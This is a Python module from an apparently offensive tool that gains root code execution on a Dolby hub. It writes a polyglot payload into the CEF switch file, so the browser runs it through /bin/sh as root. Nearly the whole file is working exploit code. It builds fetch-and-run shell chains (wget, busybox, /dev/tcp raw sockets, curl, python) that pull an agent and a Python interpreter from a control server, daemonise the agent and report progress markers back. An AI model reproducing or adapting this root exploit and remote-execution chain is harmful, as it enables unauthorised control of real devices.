"""Control server and the flag_devtools payload that reaches it.

The hub's CEF app runs as root with --no-sandbox, and the CLI's own
``devtools set-cmdline-switch`` writes an arbitrary string to
``/usr/dolby/data/poweruser/flag_devtools``. That file is read twice: the GUI
splits it on whitespace - quotes hold a value together and are taken off -
and applies every switch it finds, with no test of the name. CEF then runs it
through ``/bin/sh`` because
``--browser-subprocess-path`` points at it and ``--renderer-cmd-prefix`` is
``/bin/sh``. Semicolons separate shell commands, so the same bytes are both a
switch list and a shell script, which the hub runs as root.

The script fetches the agent from this server, starts it (the agent daemonises
itself) and then execs the real GUI binary so the hub's browser keeps running.
"""
import json
import os
import re
import socket
import sys
import threading
import time
import uuid
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

from . import blobs, util

FLAG_PATH = "/usr/dolby/data/poweruser/flag_devtools"
# Where the other firmware generation keeps the same file. Read out of each
# build's own wal-e, where the path is the string constant immediately before
# the `remote-debugging-port` the file is gated on: WAE 72 names the first,
# WAE 67 the second, and neither build contains the other path at all. A
# payload naming the wrong one hands its shell a script that is not there,
# which from off the unit looks exactly like a payload that never ran.
CEF_INIT = "/usr/dolby/data/cef_init"
FLAG_PATHS = (FLAG_PATH, CEF_INIT)
# Which generation keeps which, by the major version of the web engine the
# hub publishes as `Device.WAEVersion` - `72-3626.33` on K0008009,
# `67-3396.14` on K0005169. Read with no credentials in the connection a run
# already makes, which turns the one thing that decided whether anything ever
# ran into a lookup instead of a guess, a wait and a second attempt.
PATH_BY_WAE = {"72": FLAG_PATH, "67": CEF_INIT}


def flag_path_for_wae(version):
    """The switch file this web engine reads, or None for one nobody has seen."""
    major = str(version or "").split("-", 1)[0].split(".", 1)[0].strip()
    return PATH_BY_WAE.get(major)
AGENT_PATH = "/tmp/.dvh-agent"
PIDFILE = "/tmp/.dvh-agent.pid"
WORKDIR = "/tmp/.dvh"
# The CEF browser, which is what a renderer has to go back to being. NOT
# /usr/bin/gui: that is the Qt launcher that starts this one, and exec'ing it
# from a renderer makes a second browser, whose renderers make a third.
BROWSER_BINARY = "/usr/bin/wal-e"
GUI_BINARY = BROWSER_BINARY
AGENT_SRC = None   # resolved through blobs.path("hub", "agent.py")


# There is no 256-character limit. It looked like one because
# `devtools show-cmdline-switch` truncates its own output at about 256
# characters, so a longer payload read back "ending mid-word" while the file on
# the unit held every byte. Measured 2026-12-07 by writing rulers through the
# CLI and reading the file with root: 240, 250, 255, 256, 260 and 320
# characters all stored byte-identical, and a 599-character switch string still
# took effect on the browser.
#
# So the limit here is only a sanity bound: a payload that grows past it is a
# mistake rather than something to pass to a unit. What does NOT go here is
# anything the script can do instead - the script has no limit at all.
SWITCH_LIMIT = 600

# The one switch that answers the only question that matters on firmware
# nothing is known about: what the launcher really put on the browser's
# command line. `Browser.getBrowserCommandLine` refuses without it. It is not
# a payload hook, it executes nothing, and it leaves nothing behind.
AUTOMATION = "--enable-automation"
# What makes a `file://` page able to read the rest of the unit, which is how
# a binary comes off a hub with no root. Not in the payload: it widens the
# browser and buys the payload nothing.
FILE_ACCESS = "--allow-file-access-from-files"
# The one switch wal-e looks for before it reads the file at all.
CDP_SWITCH = "remote-debugging-port"
# What to write to empty the switch file. NOT "": epsh puts the word
# `<string>` in the file when given an empty argument (measured), so the file
# is not cleared and the next diagnosis reports that as the unit's switches.
# A space is a real argument with nothing in it, and a file holding one is
# ignored outright - wal-e never parses a file without CDP_SWITCH in it.
CLEAR = " "

SCRIPT_PATH = "/tmp/.r"
# Where the download's own complaint lands. Six characters of redirection buy
# the difference between "nothing came back" and the unit saying
# "busybox: not found" - which is the whole diagnosis on a unit whose shell
# runs and whose download does not.
ERR_PATH = "/tmp/.e"
# The payload writes this into ERR_PATH before it tries to download anything,
# so the file's first byte says the shell ran. A listing would be the obvious
# way to tell, but the browser's own directory listing may or may not show a
# dotfile and a missing file renders as an error page, so neither can be
# trusted to mean "nothing ran".
SHELL_RAN = "s"


# Ways to pull a few kilobytes onto a hub, in the order a run tries them.
#
# `busybox wget` is what every release so far used, and it is proven on WAE 72.
# It is also the single point of failure on the unit this list exists for: that
# unit's renderers DO run our shell - they render our page through it, which
# nothing but the payload could make them do - and not one byte ever reached
# the control server. The only command before the first marker is the download,
# so the download is what fails there.
#
# `shell` needs no program on the unit at all: bash opens the socket itself,
# and a two-word request line makes Python's own HTTP server answer HTTP/0.9 -
# body, no status line, no headers - so `cat` gets the script and nothing else.
# It runs in a subshell because a failed `exec` redirection kills a
# non-interactive shell, and this shell still has to exec the browser.
# `-T3`: a download in the switch file runs INSIDE a renderer the browser is
# waiting for, and the launcher gives up on an app that has not loaded in
# about fifteen seconds (measured on K0005169: `App status: FAIL_INTERNAL`
# then a reload, every 15s). busybox wget's own network timeout is 900
# seconds, so one dropped SYN would hold that renderer until the launcher
# killed it - and the whole chain with it.
FETCHERS = {
    "busybox": "busybox wget -T3 -qO%(out)s %(url)s",
    # The same two by absolute path, for a firmware whose PATH does not reach
    # them. Measured on K0008009: busybox is /bin/busybox with no
    # /usr/bin/busybox, wget is /usr/bin/wget, and there is no curl at all.
    "bbpath": "/bin/busybox wget -T3 -qO%(out)s %(url)s",
    "wget": "http_proxy= wget -T3 -qO%(out)s %(url)s",
    "wgetpath": "http_proxy= /usr/bin/wget -T3 -qO%(out)s %(url)s",
    "shell": ("(exec 3<>/dev/tcp/%(host)s/%(port)d;echo GET %(path)s>&3"
              ";cat<&3)>%(out)s"),
    "curl": "curl -sko%(out)s %(url)s",
    # Values through argv, so this survives being written into a shell script
    # where %(out)s is itself a quoted variable.
    "python": ("python3 -c \"import sys,urllib.request as u;"
               "open(sys.argv[1],'wb').write(u.urlopen(sys.argv[2]).read())\""
               " %(out)s %(url)s"),
    # Nothing on the unit at all: /bin/sh is bash on both firmware
    # generations, so bash opens the socket itself. The subshell-free form, for
    # the switch file, where a `(` cut in half by a truncating firmware would
    # take the whole line with it. A redirection that cannot connect exits this
    # shell, which the EXIT trap then turns into the handoff back to the
    # browser - so this can only ever be the last thing tried.
    "devtcp": ("exec 3<>/dev/tcp/%(host)s/%(port)d;echo GET %(path)s>&3"
               ";cat<&3>%(out)s"),
}
# The ones the default chain uses, tried in turn. There is room for them: the
# switch file has no length limit (see SWITCH_LIMIT), so the payload does not
# have to bet on one program being on the unit.
#
# `shell` is deliberately NOT among them. It needs a subshell, and a `(` that a
# truncating firmware cuts in half makes bash fail to parse the whole line -
# including the trap that hands the process back - which would leave that unit
# worse off than before. Measured: a payload cut inside a group ran nothing at
# all, not even the `echo` before it. So the chain is brace-free, paren-free
# and quote-free, and a cut in it costs only the download.
CHAIN = ("busybox", "bbpath", "wget", "wgetpath")
FETCH_ORDER = ("chain",) + tuple(FETCHERS)
# Ways that must not go in a chain or a shell function: they exit the shell
# when they fail instead of returning, so nothing after them runs.
EXITS_ON_FAIL = ("devtcp",)


# The ways of getting the hub's browser to run a shell, in the order a run
# tries them.
#
# How the hub turns the switch file into arguments, measured on WAE 72
# (2026-12-07, a prefix of our own that wrote down the argv it was handed):
#
#   --renderer-cmd-prefix=/bin/sh /path        the prefix never ran
#   --renderer-cmd-prefix='/bin/sh /path'      ran; $0=/path $1=/usr/bin/wal-e
#   --renderer-cmd-prefix="/bin/sh /path"      ran, the same way
#
# So it splits the file the way a shell would: on whitespace, with either kind
# of quote holding a value together and being taken off. A switch value with a
# bare space in it is two arguments and is lost; a quoted one is one argument.
#
# The older firmware does NOT take the quotes off - every quoted shape leaves
# its renderers dying ("renderer died" in its own log) while the unquoted one
# renders - so the unquoted shape has to stay first, and a quoted one is only
# ever a fallback.
#
#   `need` are the switches that make the shape work, `nice` the ones that only
#   widen it, and `argv0` says the browser arrives as $1 so the script can
#   `exec "$@"` instead of naming a path.
SHAPES = {
    # Proven on WAE 72, and applied on WAE 67 as well: on that unit the gpu
    # shape made its log say "gpu launch failed" and its renderers die, which
    # only a subprocess path it had accepted could cause.
    "renderer": {
        "need": ("--renderer-cmd-prefix=/bin/sh",
                 "--browser-subprocess-path=%(flag)s"),
        # A browser with no page open still starts a GPU process, so this is
        # what reaches a unit whose browser never draws anything.
        "nice": ("--gpu-launcher=/bin/sh",),
        "argv0": False,
    },
    # One switch, no subprocess path: the zygote and the GPU process go on
    # exec'ing a real binary, so nothing but the renderer is disturbed.
    "wrapped": {
        "need": ("--renderer-cmd-prefix='/bin/sh %(flag)s'",),
        "nice": (),
        "argv0": True,
    },
    # The same, but it drops the first argument and names the browser rather
    # than exec'ing whatever path it was handed. For a firmware whose service
    # manager hands the child `/usr/bin/content_renderer.service`, a path that
    # does not exist - which is what WAE 67's own log shows it doing.
    "wrapshift": {
        "need": ("--renderer-cmd-prefix='/bin/sh %(flag)s'",),
        "nice": (),
        "argv0": True,
        "shift": True,
    },
    "gpu": {
        "need": ("--gpu-launcher='/bin/sh %(flag)s'",),
        "nice": (),
        "argv0": True,
    },
    "zygote": {
        "need": ("--zygote-cmd-prefix='/bin/sh %(flag)s'",),
        "nice": (),
        "argv0": True,
    },
}
# What a run walks by itself. Only shapes that cannot leave a unit worse off
# than they found it: a quoted one kills every child on a firmware that does
# not strip the quotes - measured on WAE 67, whose switch file a 0.1.32 run
# left holding `--renderer-cmd-prefix='/bin/sh ...'` with its browser unable to
# render anything - and the walk leaves the last shape it tried armed.
#
# The quoted ones are still here for `--shape`, because they do work on WAE 72
# and would be the answer on a firmware that rejects the subprocess path.
SHAPE_ORDER = ("renderer",)
EVERY_SHAPE = ("renderer", "wrapped", "wrapshift", "gpu", "zygote")


def fetch_command(name, server, port, out=SCRIPT_PATH, path="/s", err=None):
    """A way of pulling `path` off this computer into `out` on the hub.

    `chain` is every way in turn, which is what a run uses: the unit this
    exists for has a shell that runs and a `busybox wget` that does not, and
    from off the unit those two look the same.

    With `err`, whatever the attempts say goes to that file. The redirection
    creates it before the first command runs, so the file existing is proof the
    shell ran at all - the one thing that otherwise cannot be told apart from
    the switch never taking effect.
    """
    sub = {"out": out, "path": path, "host": server, "port": port,
           "url": "http://%s:%d%s" % (server, port, path)}
    if name == "chain":
        ways = [FETCHERS[n] % sub for n in CHAIN]
    elif name in FETCHERS:
        ways = [FETCHERS[name] % sub]
    else:
        raise ValueError("no fetcher called %r" % name)
    if not err:
        return "||".join(ways)
    # Each one redirects its own complaints, rather than a group redirecting
    # all of them: a brace that gets cut in half takes the whole line with it.
    return "echo %s>%s;%s" % (
        SHELL_RAN, err, "||".join("%s 2>>%s" % (w, err) for w in ways))


def payload(server, port, cdp_port=9222, gui=BROWSER_BINARY, flag_path=FLAG_PATH,
            shape="renderer", fetch=FETCH_ORDER[0]):
    """The polyglot flag_devtools string: a CEF switch list and a tiny script.

    All it does is fetch the real script and run it, so anything added later
    goes in the script rather than here.

    The download's stderr goes to a file because this is the one command in the
    chain that runs before anything can report back, and a unit where it fails
    is otherwise indistinguishable from a unit where the shell never ran. The
    file is readable through the browser's own debugging port, with no root and
    nothing executed - see `peek`.

    It ends by exec'ing the browser with the arguments the child was launched
    with, so the process goes back to being the child CEF asked for. Handing it
    to the launcher instead starts another browser, and that multiplies: 7
    launchers and 19 browsers in 30 seconds, measured.
    """
    if shape not in SHAPES:
        raise ValueError("no payload shape called %r" % shape)
    spec = SHAPES[shape]
    if spec.get("shift"):
        # Whatever the child path was, it is not ours to trust: drop it and
        # name the browser.
        hand_back = 'shift;exec %s "$@"' % gui
    elif spec["argv0"]:
        hand_back = 'exec "$@"'
    else:
        hand_back = 'exec %s "$@"' % gui
    script = ";".join([
        # First, so that a firmware which stores less of this file than was
        # sent still hands the process back: the shell runs out of file, or
        # trips over the cut, exits, and the trap does it. On a unit that
        # stores the whole string the exec at the end gets there first and
        # this never fires.
        "trap '%s' 0" % hand_back,
        fetch_command(fetch, server, port, err=ERR_PATH),
        "sh %s" % SCRIPT_PATH,
        hand_back,
    ])
    switches = [sw % {"flag": flag_path}
                for sw in tuple(spec["need"]) + tuple(spec["nice"])]
    if cdp_port:
        switches.insert(0, "--remote-debugging-port=%d %s"
                        % (cdp_port, AUTOMATION))
    out = "%s ;%s;" % (" ".join(switches), script)
    if CDP_SWITCH not in out:
        # Measured in wal-e itself: it reads the switch file, joins its lines,
        # and looks for this string. Without it the file is never parsed at
        # all, so a payload that leaves it out is a payload that cannot run.
        raise ValueError("a switch file with no %s in it is never read by the "
                         "hub, so this payload could not run" % CDP_SWITCH)
    if len(out) > SWITCH_LIMIT:
        raise ValueError(
            "the payload is %d characters, past the %d this allows. Put it in "
            "the script instead." % (len(out), SWITCH_LIMIT))
    return out


# What each mark the payload sends back means. At module level because a
# marker nobody can explain is worse than no marker, and a gate can only
# check that from out here.
STAGE_SAYS = {
        "here": "the payload ran: a renderer or the GPU process started our "
                "shell, and the hub can reach this computer",
        "fetched": "the agent was downloaded",
        "python": "a Python was found on the unit and is being tried",
        "nopythondl": "this firmware has no Python and the one this tool "
                      "carries could not be downloaded, so the unit can "
                      "reach us for small files and not for ten megabytes",
        "gotpython": "the Python this tool carries was downloaded",
        "nounpack": "the Python this tool carries would not unpack - this "
                    "firmware has no gzip and no tar that reads one, not "
                    "even inside its own busybox",
        "ourpython": "running the agent under the Python this tool "
                     "carries, because this firmware has none",
        "pythonbroke": "the Python this tool carries unpacked and would "
                       "not run on this firmware",
        "nobrowser": "%s is NOT on this hub, so the switch cannot hand the "
                     "process back to being a renderer - the exec at the end "
                     "of it names the wrong binary on this firmware"
                     % BROWSER_BINARY,
        "nopython": "no Python on this hub at all, so the one this tool "
                    "carries is being sent instead",
        "agentlive": "an agent of this run is already on the unit and holding "
                     "its slot, so this one stood down - one at a time is the "
                     "rule, because the browser starts the payload over and "
                     "over",
    }


# Marks that mean the script has given up: it has said why and exited, so
# nothing will ever arrive after one of them. Waiting out the rest of a long
# patience on top of one is dead time - measured on K0005169, where a run sat
# for 534 s after the unit had already said it had no interpreter, and then
# restarted the unit for good measure.
TERMINAL_STAGES = ("nopythondl", "nounpack", "pythonbroke", "noagent")
# Marks that say the slow part is under way. The Python this tool carries is
# ten megabytes over the unit's own network and unpacks to thirty in a tmpfs,
# so patience has to grow when one of these arrives rather than run out in
# the middle of it.
PROGRESS_STAGES = ("gotpython", "ourpython", "python", "fetched")


HUB_PYTHON = "hubpython.tar.gz"
# Where the borrowed Python is unpacked on the unit, and the interpreter
# inside it. Under /tmp, which is a tmpfs: it costs 30 MB of RAM while a
# run lasts and is gone at the next boot, so nothing of ours survives on
# a unit that only ever borrowed it.
PY_DIR = "/tmp/.dvhpy"
PY_TGZ = "/tmp/.dvhpy.tgz"
PY_BIN = PY_DIR + "/python/bin/python3.11"
# The browser starts every renderer and its GPU process at once and each one
# runs the payload's script, so one of them has to win the right to fetch it.
PY_LOCK = "/tmp/.dvhpy.lk"
# What the interpreter said when it would not start. A marker says which of
# the failures it was; this says why, in the firmware's own words, and it is
# read back through the browser like the payload's own trace file.
PY_ERR = "/tmp/.dvhpy.err"


def run_script(server, port, agent_path=AGENT_PATH, browser=BROWSER_BINARY,
               bring_python=False):
    """What the switch fetches and runs, where length does not matter.

    Marks that it got here before Python is involved, which splits "the payload
    never ran" from "it ran and the agent would not start" - two failures that
    look identical from this end and need opposite fixes.

    Tries more than one Python, because a hub that has none is a real
    possibility and `python3` missing would otherwise look like silence.

    Every download in here goes through `get`, which tries each way in turn.
    One firmware has no `curl`, and the unit that would not take the payload
    was being asked to run `busybox wget` for every single step including the
    first marker - so one missing program made the whole chain silent.
    """
    ways = "\n".join(
        "  %s && [ -s \"$1\" ] && return 0"
        % fetch_command(n, server, port, out='"$1"', path='"$2"')
        for n in FETCH_ORDER if n != "chain" and n not in EXITS_ON_FAIL)
    out = [
        "#!/bin/sh",
        "get() {",
        ways,
        "  return 1",
        "}",
        # A marker has no body worth keeping, so it cannot be tested for size;
        # reaching the server is the whole point of it.
        "hit() { get /tmp/.k \"$1\" >/dev/null 2>&1; rm -f /tmp/.k; }",
        # What the firmware said, safe to put in a URL. Everything but
        # letters, digits and `._-` becomes an underscore, newlines included,
        # so one line of it travels in the marker's own query string. On the
        # firmware this exists for the browser has no page to read the file
        # with - the payload's switches leave it with no zygote - so this is
        # the only account of why its interpreter would not start.
        "why() { tr -c 'A-Za-z0-9._-' '_' < \"$1\" 2>/dev/null | cut -c1-160; }",
        "hit /m/here",
        # The switch ends by exec'ing the browser binary, which has only ever
        # been checked on one firmware. If that path is wrong the subprocess
        # dies after this script instead of becoming the renderer it was meant
        # to be, and the browser may stop spawning them.
        "[ -x %s ] || hit /m/nobrowser" % browser,
        # Into a name of its own and then moved, which is atomic: the
        # browser starts its GPU process and its renderers together, every
        # one of them runs this script, and they were all writing this one
        # path at once and then running whatever it had become.
        "A=%s.$$" % agent_path,
        "if get $A /a 2>>%s; then mv -f $A %s; else rm -f $A;"
        " hit /m/noagent?$(why %s); fi" % (ERR_PATH, agent_path, ERR_PATH),
        "hit /m/fetched",
    ]
    if not bring_python:
        out += [
            "for p in python3 python /usr/bin/python3 /usr/bin/python; do",
            "  command -v $p >/dev/null 2>&1 || continue",
            "  hit /m/python",
            "  $p %s && exit 0" % agent_path,
            "done",
        ]
    # No interpreter on this firmware, so it borrows the one this tool
    # carries. Unpacked with gzip piped into tar first: busybox tar only
    # reads a compressed archive itself where the build enabled it, and
    # the unit this exists for is a 2019 busybox 1.24.1.
    if not bring_python:
        out.append("hit /m/nopython")
    # Exactly one process does this, because the browser starts its renderers
    # and its GPU process together and every one of them runs this script: on
    # K0008009 that was six downloads of ten megabytes and six unpacks of
    # thirty into the same tmpfs at the same moment, and what came out of it
    # did not run. `mkdir` is the lock, being the one thing a shell can do
    # atomically everywhere.
    #
    # The others wait a little and then hand back to the browser rather than
    # queue behind it - the launcher kills a renderer that takes too long, and
    # one working interpreter is all the unit needs. A winner that dies half
    # way leaves the lock behind, so a loser that waited and got nothing takes
    # the lock away again for the next renderer to try.
    out += [
        # The hub has no /lib64. Its loader is /lib/ld-linux-x86-64.so.2, and
        # a portable CPython names /lib64/ld-linux-x86-64.so.2 as its ELF
        # interpreter - so exec fails with ENOENT and the shell reports "No
        # such file or directory" about a file that is plainly there, which
        # reads as a corrupt download and is nothing of the kind. Starting it
        # through the loader this firmware does have costs nothing and keeps
        # sys.executable right, because ld.so passes the path on as argv[0].
        "LD=",
        "for L in /lib64/ld-linux-x86-64.so.2 /lib/ld-linux-x86-64.so.2; do",
        "  [ -x $L ] && LD=$L && break",
        "done",
        # An interpreter an earlier run left behind is reused, but only once
        # it has answered for itself. A tree left torn by an older build of
        # this tool passed `-x` and was run on every attempt for ever, and
        # "unpacked and would not run" was all it ever said.
        "[ -x %s ] && ! $LD %s -c \"\" 2>%s && rm -rf %s"
        % (PY_BIN, PY_BIN, PY_ERR, PY_DIR),
        "if [ ! -x %s ]; then" % PY_BIN,
        "  if mkdir %s 2>/dev/null; then" % PY_LOCK,
        "    get %s /p || { hit /m/nopythondl; rmdir %s; exit 1; }"
        % (PY_TGZ, PY_LOCK),
        "    hit /m/gotpython",
        "    T=%s.new; rm -rf $T; mkdir -p $T" % PY_DIR,
        "    B=$T/python/bin/python3.11",
        # Four ways to unpack, each one tried only if the ones before it
        # produced nothing. Guarded on the file rather than chained on exit
        # status, because a pipeline reports the status of its LAST command:
        # with no `gzip` in PATH, `gzip -dc | tar xf -` is a tar reading an
        # empty pipe, which busybox tar exits 0 on - so an `||` chain would
        # stop there having extracted nothing at all.
        #
        # The busybox forms matter because an applet being compiled into
        # busybox is not the same as there being a symlink for it in PATH.
        # Measured on the WAE 67 binary: gzip, gunzip and tar are all applets
        # in that build, and the download chain already learned this lesson
        # for wget - one missing name made a whole run silent.
        "    [ -f $B ] || (gzip -dc %s | tar xf - -C $T) 2>/dev/null" % PY_TGZ,
        "    [ -f $B ] || tar xzf %s -C $T 2>/dev/null" % PY_TGZ,
        "    [ -f $B ] || (busybox gzip -dc %s | busybox tar xf - -C $T)"
        " 2>/dev/null" % PY_TGZ,
        "    [ -f $B ] || busybox tar xzf %s -C $T 2>/dev/null" % PY_TGZ,
        "    [ -f $B ] || (gunzip -c %s | tar xf - -C $T) 2>/dev/null" % PY_TGZ,
        "    rm -f %s" % PY_TGZ,
        # Moved into place only once it has been seen to run, so a torn
        # unpack is never what the next renderer finds and tries.
        "    if $LD $B -c \"\" 2>%s; then" % PY_ERR,
        "      rm -rf %s; mv $T %s" % (PY_DIR, PY_DIR),
        "    else",
        "      [ -f $B ] && hit /m/pythonbroke?$(why %s)"
        " || hit /m/nounpack?$(why %s)" % (PY_ERR, PY_ERR),
        "      rm -rf $T; rmdir %s; exit 1" % PY_LOCK,
        "    fi",
        "  else",
        "    n=0",
        "    while [ ! -x %s ] && [ $n -lt 12 ]; do sleep 1; n=$((n+1)); done"
        % PY_BIN,
        "    [ -x %s ] || { rmdir %s 2>/dev/null; exit 0; }" % (PY_BIN, PY_LOCK),
        "  fi",
        "fi",
        "[ -x %s ] || { hit /m/nounpack?$(why %s); exit 1; }" % (PY_BIN, PY_ERR),
        "hit /m/ourpython",
        # The agent's own stderr to the same file, so a marker that says it
        # would not start arrives with the reason it would not.
        "$LD %s %s 2>%s && exit 0" % (PY_BIN, agent_path, PY_ERR),
        "hit /m/pythonbroke?$(why %s)" % PY_ERR,
        "",
    ]
    return "\n".join(out)


# What the flag file must contain for the payload to be in it. These are the
# two halves of it - the shell commands and the switch that makes CEF run the
# file through /bin/sh - so neither can be absent from a live payload,
# and a check against them cannot rot the way a check against a path did.
# A payload is the script path plus some way of getting a shell to run the
# file. The second half is a list and not one switch on purpose: when a new
# shape was added that prefixes the zygote instead of the renderer, a check
# for the renderer switch alone called it "not a payload" - which would have
# let `clear_payload` report a unit clean while that file could still run
# commands on it as root.
PAYLOAD_HOOKS = ("--renderer-cmd-prefix=", "--zygote-cmd-prefix=",
                 "--gpu-launcher=", "--utility-cmd-prefix=",
                 "--browser-subprocess-path=")


def looks_like_payload(text):
    """Is this flag-file content one of ours?

    Used both ways round: to confirm a payload was stored, and to confirm one
    was removed - and the second is the one that matters, because calling a
    unit clean while that file is still on it leaves something there that runs
    commands as root.

    Keyed on the hooks alone. It used to want the script's path as well, and
    every time the payload was rearranged that moved: first a path the payload
    stopped containing, then far enough along the string that half a payload -
    which still leaves the file running commands - was called clean. The
    hooks are the thing that cannot be absent from a payload, because they are
    the payload: no firmware puts any of them in that file by itself, and the
    debugging port this tool leaves behind instead contains none of them.
    """
    return bool(text) and any(h in text for h in PAYLOAD_HOOKS)


def plain_switches(cdp_port=9222):
    """What to leave behind instead of the payload. Empty string means none."""
    if not cdp_port:
        return ""
    return "--remote-debugging-port=%d %s" % (cdp_port, AUTOMATION)


def local_ip(peer):
    """The address of ours that `peer` would reply to.

    Nothing is sent - connecting a UDP socket only asks the routing table
    which of our addresses would be used - but it can still fail, and the two
    ways it does are worth telling apart by name rather than by errno: an
    address or hostname that does not resolve, and a network this machine has
    no route to at all. Both used to come out of `Control.__init__` as a bare
    OSError with nothing in it that says what to do.
    """
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect((peer, 9))
        return s.getsockname()[0]
    except socket.gaierror as e:
        raise OSError("%r is not an address this machine can resolve (%s). Give "
                      "the unit's IP address." % (peer, e))
    except OSError as e:
        raise OSError("this machine has no route to %s (%s), so there is no "
                      "address of ours the unit could call back on. Check it "
                      "is on the same network as this computer." % (peer, e))
    finally:
        s.close()


def spawn_renderer(host, cdp_port=9222, timeout=8.0):
    """Ask the hub's browser to open a page, which spawns a renderer.

    The payload is a renderer command prefix: no renderer, no payload. A unit
    was found running its browser with `/json/list` empty - nothing drawn, so
    nothing to prefix - and waiting for the GUI to produce one by itself is
    waiting on something that may never happen.

    Chrome 67 serves `/json/new?<url>` over the same debugging port our switch
    opened. Returns what it said, or None.
    """
    import urllib.request

    url = "http://%s:%d/json/new?about:blank" % (host, cdp_port)
    try:
        req = urllib.request.Request(url, method="PUT")
        with urllib.request.urlopen(req, timeout=timeout) as f:
            return f.read().decode("utf-8", "replace")
    except Exception:
        pass
    try:                       # Chrome 67 and older answer a plain GET
        with urllib.request.urlopen(url, timeout=timeout) as f:
            return f.read().decode("utf-8", "replace")
    except Exception as e:
        util.debug("could not open a page on %s: %s" % (url, e))
        return None


def create_target(host, cdp_port=9222, url="about:blank", timeout=12.0):
    """Ask the browser to make a page, over its own DevTools websocket.

    The HTTP `/json/new` route answers 500 on CEF, but the browser-level
    websocket is a separate implementation and CEF supports part of the Target
    domain over it. A page here means a renderer, and a renderer is the only
    thing that runs the payload - so this works even on a unit whose app will
    not load anything, which is the state that stopped every other approach.

    Returns (ok, what the browser said).
    """
    import json as _json
    import urllib.request
    from . import dapi

    try:
        with urllib.request.urlopen("http://%s:%d/json/version" % (host, cdp_port),
                                    timeout=timeout) as f:
            ws = _json.loads(f.read().decode("utf-8", "replace")).get(
                "webSocketDebuggerUrl") or ""
    except Exception as e:
        return False, "no /json/version: %s" % e
    if "/devtools/" not in ws:
        return False, "this browser offers no debugger websocket"
    path = ws[ws.index("/devtools/"):]

    sock = None
    try:
        sock = dapi._Socket(host, cdp_port, False, timeout, path=path)
        sock.send(_json.dumps({"id": 1, "method": "Target.createTarget",
                               "params": {"url": url}}))
        for _ in range(6):
            reply = sock.recv()
            if reply is None:
                break
            try:
                msg = _json.loads(reply)
            except ValueError:
                continue
            if msg.get("id") != 1:
                continue
            if "error" in msg:
                return False, str(msg["error"])[:200]
            return True, str(msg.get("result"))[:200]
        return False, "the browser never answered Target.createTarget"
    except Exception as e:
        return False, "%s: %s" % (e.__class__.__name__, e)
    finally:
        try:
            if sock:
                sock.close()
        except Exception:
            pass


def browser_command_line(host, cdp_port=9222, timeout=8.0):
    """What the hub's browser says it was started with, or None.

    The one question nothing else answers: the debugging port being open
    proves wal-e read the switch file - it looks for that switch name before
    it parses anything - and that the port reached CEF. It says nothing about
    the rest. Read out of the binary: there is no whitelist, every switch in
    the file is applied, and the only name treated specially is
    `remote-debugging-port` itself.

    Read-only, over the debugging port that is already open.
    """
    args = browser_argv(host, cdp_port, timeout)[0]
    return " ".join(args) if args else None


def browser_argv(host, cdp_port=9222, timeout=8.0):
    """(the browser's own argv as a list, why not) - one of the two is None.

    Separate from the line above because the reason is worth having: a build
    with no such method and a build that wants `--enable-automation` both
    answer "no", and only one of them is worth doing anything about.

    Measured on K0008009: with `--enable-automation` in the switch file this
    returns the launcher's switches, CEF's, and ours at the end - on the
    browser's own websocket, which answers with no renderer alive.
    """
    import json as _json
    import urllib.request
    from . import dapi

    try:
        with urllib.request.urlopen("http://%s:%d/json/version" % (host, cdp_port),
                                    timeout=timeout) as f:
            ws = _json.loads(f.read().decode("utf-8", "replace")).get(
                "webSocketDebuggerUrl") or ""
    except Exception as e:
        return None, "nothing answered on tcp/%d (%s)" % (cdp_port, str(e)[:80])
    if "/devtools/" not in ws:
        return None, "the debugging port named no browser websocket"
    sock = None
    why = None
    try:
        sock = dapi._Socket(host, cdp_port, False, timeout,
                            path=ws[ws.index("/devtools/"):])
        sock.send(_json.dumps({"id": 1, "method": "Browser.getBrowserCommandLine"}))
        for _ in range(8):
            reply = sock.recv()
            if reply is None:
                break
            try:
                msg = _json.loads(reply)
            except ValueError:
                continue
            if msg.get("id") != 1:
                continue
            if "error" in msg:
                why = (msg["error"].get("message")
                       or _json.dumps(msg["error"]))[:200]
                break
            args = (msg.get("result") or {}).get("arguments")
            if args:
                return list(args), None
            why = "the browser answered with no arguments"
            break
        return None, why or "the browser never answered"
    except Exception as e:
        return None, str(e)[:120]
    finally:
        try:
            if sock:
                sock.close()
        except Exception:
            pass


# One switch out of the switch file, with a quoted value held together - the
# tokens the launcher is meant to produce, which is what the argv is compared
# against. Splitting on whitespace instead breaks the one token the comparison
# exists for.
SWITCH_IN_FILE = re.compile(
    r"""--[A-Za-z0-9-]+(?:=(?:'[^']*'|"[^"]*"|[^\s;]*))?""")


def how_it_split(stored, argv):
    """What the launcher did to the switch string, out of the argv it made.

    The question every quoted shape rests on, answered by comparison instead
    of by whether a renderer lived. `stored` is what the switch file holds,
    `argv` the browser's own argv as a list - the boundaries between arguments
    are the whole point, so a joined string will not do.

    Returns [(token, verdict)] for the switches in `stored`:

        whole     one argument, quotes taken off: the shape works here
        quoted    one argument with its quotes still on, so the program named
                  inside it does not exist and every child through it dies
        split     the quotes were dropped and the value became two arguments,
                  so the switch kept only its first word
        missing   it never reached the browser at all
    """
    if not stored or not argv:
        return []
    head = stored.split(" ;", 1)[0]
    out = []
    for tok in SWITCH_IN_FILE.findall(head):
        bare = tok.replace("'", "").replace('"', "")
        first = bare.split(" ", 1)[0]
        if bare in argv:
            verdict = "whole"
        elif tok in argv or tok.split(" ", 1)[0] in argv:
            # kept as one argument, or kept and then split on the space: both
            # name a program that is not there, and both kill every child
            verdict = "quoted"
        elif first in argv:
            verdict = "whole" if first == bare else "split"
        else:
            verdict = "missing"
        out.append((tok, verdict))
    return out


def browser_answers(host, cdp_port=9222, timeout=5.0):
    """Is there a live browser behind the debugging port, or just a socket?

    When wal-e restarts, the outgoing process keeps tcp/9222 until it exits
    and the incoming one logs "Cannot start http server for devtools" - so the
    port is open, the browser that owns it is dying, and the live browser has
    no debugging port at all. A TCP connect cannot tell those apart; asking
    for /json/version can.
    """
    import json as _json
    import urllib.request

    try:
        with urllib.request.urlopen("http://%s:%d/json/version" % (host, cdp_port),
                                    timeout=timeout) as f:
            got = _json.loads(f.read().decode("utf-8", "replace"))
        return got.get("Browser") or "a browser that would not name itself"
    except Exception:
        return None


def browser_id(host, cdp_port=9222, timeout=5.0):
    """Which browser process is behind the debugging port, or None.

    The uuid in the browser's own debugger websocket URL, which is new for
    every browser process. It is the only thing that separates the browser
    that has just read the switch file this run wrote from one an earlier run
    left holding that port - and the second answers every other question
